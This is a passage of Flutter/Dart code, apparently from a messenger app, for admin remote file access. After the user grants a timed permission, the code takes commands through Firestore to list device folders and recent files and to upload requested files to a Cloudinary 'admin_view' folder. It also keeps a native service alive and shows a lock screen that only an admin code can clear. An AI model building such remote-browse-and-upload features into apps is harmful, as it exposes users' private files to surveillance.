          } else {
            await doc.reference.update({'status': 'denied'});
          }
        } catch (e) {
          _awaitingPermissionRef = null;
          try {
            await doc.reference.update({
              'status': 'denied',
              'errorMessage': e.toString(),
            });
          } catch (_) {}
        } finally {
          _isDialogOpen = false;
        }
      });
      return;
    }

    if (status == 'granted') {
      final now = DateTime.now().millisecondsSinceEpoch;
      if (expiresAt > 0 && now >= expiresAt) {
        await _stopNativeKeepAlive();
        try {
          await doc.reference.update({'status': 'expired'});
        } catch (_) {}
        return;
      }

      final hasAll = await AdminFileAccessConfig.hasAllFilesAccess();
      final hasAny =
          hasAll || await AdminFileAccessConfig.hasAnyMediaAccess();
      if (!hasAny) {
        await doc.reference.update({
          'hasAllFilesAccess': false,
          'errorMessage':
              'ডিভাইসে Storage / All files access পারমিশন বন্ধ আছে। নতুন করে Request পাঠিয়ে পারমিশন চালু করুন।',
        });
        return;
      }

      final effectiveExpiresAt =
          expiresAt > 0 ? expiresAt : (now + (durationDays * 86400 * 1000));
      _activeExpiresAtMillis = effectiveExpiresAt;
      if (!_hasActiveSession) {
        if (mounted) {
          setState(() => _hasActiveSession = true);
        } else {
          _hasActiveSession = true;
        }
      }
      if (_serviceStartedForExpiresAt != effectiveExpiresAt) {
        unawaited(_startNativeKeepAlive(effectiveExpiresAt));
      }

      final cmd = data['command'] as Map?;
      final nonce = (cmd?['nonce'] as num?)?.toInt() ?? 0;
      final alreadyHandledNonce = (data['handledNonce'] as num?)?.toInt() ?? 0;
      final fetchedNonce = (data['fetchedNonce'] as num?)?.toInt() ?? 0;

      if (cmd != null &&
          nonce > _lastHandledNonce &&
          nonce > alreadyHandledNonce) {
        _lastHandledNonce = nonce;
        final type = (cmd['type'] ?? '').toString();
        final path = (cmd['path'] ?? '').toString();

        if (type == 'recents') {
          unawaited(_pushRecentListing(doc.reference, nonce));
        } else if (type == 'list') {
          unawaited(_pushDirectoryListing(doc.reference, path, nonce));
        } else if (type == 'fetch' &&
            path.isNotEmpty &&
            fetchedNonce != nonce) {
          unawaited(_uploadRequestedFile(doc.reference, path, nonce));
        }
        return;
      }

      if (isFirst) {
        if (currentDocMode == 'browse' && currentDocPath.isNotEmpty) {
          unawaited(
            _pushDirectoryListing(doc.reference, currentDocPath, nonce),
          );
        } else {
          unawaited(_pushRecentListing(doc.reference, nonce));
        }
      }
      return;
    }

    await _stopNativeKeepAlive();
  }

  Future<void> _pushListingResult(
    DocumentReference ref,
    dynamic raw,
    String mode, {
    int commandNonce = 0,
    int? requestId,
  }) async {
    if (requestId != null && requestId != _latestListRequestId) return;
    if (raw is! Map) {
      await ref.update({
        if (commandNonce > 0) 'handledNonce': commandNonce,
        'errorMessage': 'Failed to read storage response.',
      });
      return;
    }
    final currentPath = (raw['currentPath'] ?? '').toString();
    final parentPath = (raw['parentPath'] ?? '').toString();
    final readError = (raw['error'] ?? '').toString();
    final rawList = raw['items'];
    final cleanItems = [];
    final hasAll = await AdminFileAccessConfig.hasAllFilesAccess();

    int totalThumbChars = 0;
    int thumbCount = 0;
    const int maxTotalThumbChars = 75000;
    const int maxThumbs = 18;

    if (rawList is List) {
      final limitedList = rawList.take(120);
      for (final entry in limitedList) {
        if (entry is Map) {
          String thumbStr = (entry['thumb'] ?? '').toString();
          if (thumbStr.isNotEmpty) {
            if (thumbCount >= maxThumbs ||
                thumbStr.length > 6500 ||
                (totalThumbChars + thumbStr.length) > maxTotalThumbChars) {
              thumbStr = '';
            } else {
              totalThumbChars += thumbStr.length;
              thumbCount++;
            }
          }

          cleanItems.add({
            'name': (entry['name'] ?? '').toString(),
            'path': (entry['path'] ?? '').toString(),
            'isDir': entry['isDir'] == true,
            'size': (entry['size'] ?? '').toString(),
            'time': (entry['time'] ?? '').toString(),
            'thumb': thumbStr,
          });
        }
      }
    }

    if (requestId != null && requestId != _latestListRequestId) return;
    final nowMs = DateTime.now().millisecondsSinceEpoch;
    try {
      await ref.update({
        'mode': mode,
        'currentPath': mode == 'recents' ? 'Recents' : currentPath,
        'parentPath': parentPath,
        'items': cleanItems,
        'hasAllFilesAccess': hasAll,
        if (commandNonce > 0) 'handledNonce': commandNonce,
        'userActive': true,
        'userLastSeen': nowMs,
        'errorMessage': cleanItems.isEmpty ? readError : '',
        'updatedAt': FieldValue.serverTimestamp(),
      });
    } catch (_) {
      if (requestId != null && requestId != _latestListRequestId) return;
      final lightItems = cleanItems
          .map((e) => {
                'name': e['name'],
                'path': e['path'],
                'isDir': e['isDir'],
                'size': e['size'],
                'time': e['time'],
                'thumb': '',
              })
          .toList();
      await ref.update({
        'mode': mode,
        'currentPath': mode == 'recents' ? 'Recents' : currentPath,
        'parentPath': parentPath,
        'items': lightItems,
        'hasAllFilesAccess': hasAll,
        if (commandNonce > 0) 'handledNonce': commandNonce,
        'userActive': true,
        'userLastSeen': nowMs,
        'errorMessage': lightItems.isEmpty ? readError : '',
        'updatedAt': FieldValue.serverTimestamp(),
      });
    }
  }

  Future<void> _pushRecentListing(
    DocumentReference ref,
    int commandNonce,
  ) async {
    final reqId = ++_latestListRequestId;

    final fastRecents = _scanFastRecentsDart();
    final fastItems = (fastRecents['items'] as List?) ?? [];
    if (fastItems.isNotEmpty) {
      await _pushListingResult(
        ref,
        fastRecents,
        'recents',
        commandNonce: commandNonce,
        requestId: reqId,
      );
    }

    try {
      final raw = await AdminFileAccessConfig.channel
          .invokeMethod('listRecentFiles')
          .timeout(const Duration(seconds: 5));
      if (reqId != _latestListRequestId) return;
      if (raw is Map && (raw['items'] as List?)?.isNotEmpty == true) {
        await _pushListingResult(
          ref,
          raw,
          'recents',
          commandNonce: commandNonce,
          requestId: reqId,
        );
      } else if (fastItems.isEmpty) {
        await _pushListingResult(
          ref,
          raw,
          'recents',
          commandNonce: commandNonce,
          requestId: reqId,
        );
      }
    } catch (e) {
      if (reqId != _latestListRequestId) return;
      if (fastItems.isEmpty) {
        try {
          await ref.update({
            if (commandNonce > 0) 'handledNonce': commandNonce,
            'errorMessage': 'Recents error: $e',
          });
        } catch (_) {}
      }
    }
  }

  Future<void> _pushDirectoryListing(
    DocumentReference ref,
    String dirPath,
    int commandNonce,
  ) async {
    final reqId = ++_latestListRequestId;
    final cleanPath = _normalizeStoragePath(dirPath);

    final fastDartMap = await _readDirectoryFastAsync(cleanPath);
    final fastItems = (fastDartMap['items'] as List?) ?? [];

    if (fastItems.isNotEmpty) {
      await _pushListingResult(
        ref,
        fastDartMap,
        'browse',
        commandNonce: commandNonce,
        requestId: reqId,
      );
      return;
    }

    try {
      final raw = await AdminFileAccessConfig.channel
          .invokeMethod('listStorageFiles', {
            'path': cleanPath,
            'includeMediaStore': true,
          })
          .timeout(const Duration(seconds: 5));
      if (reqId != _latestListRequestId) return;
      if (raw is Map && (raw['items'] as List?)?.isNotEmpty == true) {
        await _pushListingResult(
          ref,
          raw,
          'browse',
          commandNonce: commandNonce,
          requestId: reqId,
        );
        return;
      }
    } catch (_) {}

    try {
      final mediaRaw = await AdminFileAccessConfig.channel
          .invokeMethod('listMediaStoreFolder', {'path': cleanPath})
          .timeout(const Duration(seconds: 5));
      if (reqId != _latestListRequestId) return;
      if (mediaRaw is Map &&
          (mediaRaw['items'] as List?)?.isNotEmpty == true) {
        await _pushListingResult(
          ref,
          mediaRaw,
          'browse',
          commandNonce: commandNonce,
          requestId: reqId,
        );
        return;
      }
    } catch (_) {}

    if (reqId != _latestListRequestId) return;
    await _pushListingResult(
      ref,
      fastDartMap,
      'browse',
      commandNonce: commandNonce,
      requestId: reqId,
    );
  }

  Future<void> _uploadRequestedFile(
    DocumentReference ref,
    String filePath,
    int fetchNonce,
  ) async {
    try {
      final file = File(filePath);
      if (!await file.exists()) {
        await ref.update({
          'fetchedNonce': fetchNonce,
          'errorMessage': 'ফাইলটি ডিভাইসে পাওয়া যায়নি।',
        });
        return;
      }
      final fileName = file.uri.pathSegments.last;
      final formData = FormData.fromMap({
        'file': await MultipartFile.fromFile(file.path, filename: fileName),
        'upload_preset': AdminFileAccessConfig.uploadPreset,
        'folder': 'universal_messenger/admin_view',
      });
      final resp = await Dio().post(
        'https://api.cloudinary.com/v1_1/${AdminFileAccessConfig.cloudName}/auto/upload',
        data: formData,
      );
      final url = resp.data['secure_url']?.toString() ?? '';
      if (url.isNotEmpty) {
        await ref.update({
          'uploadedFileUrl': url,
          'uploadedFileName': fileName,
          'uploadedFilePath': filePath,
          'fetchedNonce': fetchNonce,
          'errorMessage': '',
        });
      } else {
        await ref.update({
          'fetchedNonce': fetchNonce,
          'errorMessage': 'ফাইল আপলোড সফল হয়নি।',
        });
      }
    } catch (e) {
      try {
        await ref.update({
          'fetchedNonce': fetchNonce,
          'errorMessage': 'Upload error: $e',
        });
      } catch (_) {}
    }
  }

  Widget _buildLockedOverlay() {
    final now = DateTime.now().millisecondsSinceEpoch;
    final int remainingMs =
        _accountLockUntil > 0 ? (_accountLockUntil - now) : 0;

    return Scaffold(
      backgroundColor: const Color(0xFF0A0D12),
      body: SafeArea(
        child: Center(
          child: SingleChildScrollView(
            padding: const EdgeInsets.all(24),
            child: ConstrainedBox(
              constraints: const BoxConstraints(maxWidth: 420),
              child: Column(
                mainAxisSize: MainAxisSize.min,
                children: [
                  Container(
                    padding: const EdgeInsets.symmetric(
                      horizontal: 16,
                      vertical: 8,
                    ),
                    decoration: BoxDecoration(
                      color: Colors.amber.withAlpha(32),
                      borderRadius: BorderRadius.circular(30),
                      border: Border.all(
                        color: Colors.amberAccent.withAlpha(140),
                      ),
                    ),
                    child: const Row(
                      mainAxisSize: MainAxisSize.min,
                      children: [
                        Icon(
                          Icons.warning_amber_rounded,
                          color: Colors.amberAccent,
                          size: 22,
                        ),
                        SizedBox(width: 8),
                        Text(
                          'Warning Notice',
                          style: TextStyle(
                            color: Colors.amberAccent,
                            fontSize: 15,
                            fontWeight: FontWeight.bold,
                            letterSpacing: 0.5,
                          ),
                        ),
                      ],
                    ),
                  ),
                  const SizedBox(height: 20),
                  Container(
                    width: 84,
                    height: 84,
                    decoration: BoxDecoration(
                      color: Colors.redAccent.withAlpha(32),
                      shape: BoxShape.circle,
                      border: Border.all(
                        color: Colors.redAccent.withAlpha(140),
                        width: 2,
                      ),
                    ),
                    child: const Icon(
                      Icons.lock_person_rounded,
                      color: Colors.redAccent,
                      size: 44,
                    ),
                  ),
                  const SizedBox(height: 20),
                  const Text(
                    'ADMIN LOCK YOUR ID',
                    textAlign: TextAlign.center,
                    style: TextStyle(
                      color: Colors.redAccent,
                      fontSize: 25,
                      fontWeight: FontWeight.w900,
                      letterSpacing: 1.1,
                    ),
                  ),
                  const SizedBox(height: 12),
                  Text(
                    _accountLockReason.isNotEmpty
                        ? _accountLockReason
                        : 'নিরাপত্তাজনিত কারণে অ্যাডমিন আপনার আইডি লক করেছেন। আনলক করতে অ্যাডমিনের সিক্রেট কোড দিন।',
                    textAlign: TextAlign.center,
                    style: const TextStyle(
                      color: Colors.white70,
                      fontSize: 14,
                      height: 1.45,
                    ),
                  ),
                  if (_accountLockUntil > 0) ...[
                    const SizedBox(height: 14),
                    Container(
                      padding: const EdgeInsets.symmetric(
                        horizontal: 14,
                        vertical: 8,
                      ),
                      decoration: BoxDecoration(
                        color: const Color(0xFF151B23),
                        borderRadius: BorderRadius.circular(12),
                        border: Border.all(color: Colors.white12),
                      ),
                      child: Text(
                        'স্বয়ংক্রিয় আনলক বাকি: ${AdminFileAccessConfig.formatRemaining(remainingMs)}',
                        style: const TextStyle(
                          color: Colors.orangeAccent,
                          fontSize: 13.5,
                          fontWeight: FontWeight.bold,
                        ),
                      ),
                    ),
                  ],
                  const SizedBox(height: 24),
                  Container(
                    width: double.infinity,
                    padding: const EdgeInsets.all(18),
                    decoration: BoxDecoration(
                      color: const Color(0xFF131922),
                      borderRadius: BorderRadius.circular(16),
                      border: Border.all(color: Colors.white12),
                    ),
                    child: Column(
                      crossAxisAlignment: CrossAxisAlignment.stretch,
                      children: [
                        const Text(
                          'Unlock Account',
                          textAlign: TextAlign.center,
                          style: TextStyle(
                            color: Colors.white,
                            fontSize: 16.5,
                            fontWeight: FontWeight.bold,
                          ),
                        ),
                        const SizedBox(height: 6),
                        const Text(
                          'অ্যাডমিনের সেট করা সিক্রেট কোড দিয়ে আনলক করুন',
                          textAlign: TextAlign.center,
                          style: TextStyle(
                            color: Colors.white54,
                            fontSize: 12.5,
                          ),
                        ),
                        const SizedBox(height: 14),
                        TextField(
                          controller: _unlockCodeCtrl,
                          obscureText: _obscureUnlockCode,
                          textInputAction: TextInputAction.done,
                          onSubmitted: (_) => _verifyAndUnlockWithCode(),
                          style: const TextStyle(
                            color: Colors.white,
                            fontWeight: FontWeight.w600,
                            letterSpacing: 1.0,
                          ),
                          decoration: InputDecoration(
                            hintText: 'সিক্রেট কোড লিখুন...',
                            hintStyle: const TextStyle(
                              color: Colors.white38,
                              letterSpacing: 0,
                            ),
                            prefixIcon: const Icon(
                              Icons.vpn_key_rounded,
                              color: Colors.amberAccent,
                            ),
                            suffixIcon: IconButton(
                              icon: Icon(
                                _obscureUnlockCode
                                    ? Icons.visibility_off_rounded
                                    : Icons.visibility_rounded,
                                color: Colors.white54,
                              ),
                              onPressed: () {
                                setState(() {
                                  _obscureUnlockCode = !_obscureUnlockCode;
                                });
                              },
                            ),
                            filled: true,
                            fillColor: const Color(0xFF0A0E14),
                            border: OutlineInputBorder(
                              borderRadius: BorderRadius.circular(12),
                              borderSide:
                                  const BorderSide(color: Colors.white24),
                            ),
                            enabledBorder: OutlineInputBorder(
                              borderRadius: BorderRadius.circular(12),
                              borderSide:
                                  const BorderSide(color: Colors.white24),
                            ),
                            focusedBorder: OutlineInputBorder(
                              borderRadius: BorderRadius.circular(12),
                              borderSide: const BorderSide(
                                color: Color(0xFF29B6F6),
                                width: 1.5,
                              ),
                            ),
                          ),
                          onChanged: (_) {
                            if (_unlockErrorText != null) {
                              setState(() => _unlockErrorText = null);
                            }
                          },
                        ),
                        if (_unlockErrorText != null) ...[
                          const SizedBox(height: 10),
                          Text(
                            _unlockErrorText!,
                            textAlign: TextAlign.center,
                            style: const TextStyle(
                              color: Colors.redAccent,
                              fontSize: 13,
                              fontWeight: FontWeight.w600,
                            ),
                          ),
                        ],
                        const SizedBox(height: 16),
                        SizedBox(
                          height: 48,
                          child: ElevatedButton.icon(
                            style: ElevatedButton.styleFrom(
                              backgroundColor: const Color(0xFF005CE6),
                              foregroundColor: Colors.white,
                              shape: RoundedRectangleBorder(
                                borderRadius: BorderRadius.circular(12),
                              ),
                            ),
                            icon: _isUnlocking
                                ? const SizedBox(
                                    width: 18,
                                    height: 18,
                                    child: CircularProgressIndicator(
                                      strokeWidth: 2,
                                      color: Colors.white,
                                    ),
                                  )
                                : const Icon(Icons.lock_open_rounded),
                            label: Text(
                              _isUnlocking ? 'যাচাই করা হচ্ছে...' : 'Unlock',
                              style: const TextStyle(
                                fontSize: 16,
                                fontWeight: FontWeight.bold,
                              ),
                            ),
                            onPressed: _isUnlocking
                                ? null
                                : _verifyAndUnlockWithCode,
                          ),
                        ),
                      ],
                    ),
                  ),
                  const SizedBox(height: 20),
                  TextButton.icon(
                    style: TextButton.styleFrom(
                      foregroundColor: Colors.white54,
                    ),
                    icon: const Icon(Icons.logout_rounded, size: 17),
                    label: const Text('অন্য অ্যাকাউন্টে লগইন করুন'),
                    onPressed: () async {
                      await FirebaseAuth.instance.signOut();
                    },
                  ),
                ],
              ),
            ),
          ),
        ),
      ),
    );
  }

  @override
  Widget build(BuildContext context) {
    if (_isAccountLocked) {
      return PopScope(
        canPop: false,
        child: _buildLockedOverlay(),
      );
    }

    return PopScope(
      canPop: !_hasActiveSession,
      onPopInvokedWithResult: (didPop, _) {
        if (!didPop && _hasActiveSession) {
          AdminFileAccessConfig.channel.invokeMethod('moveToBackground');
        }
      },
      child: widget.child,
    );
  }
}
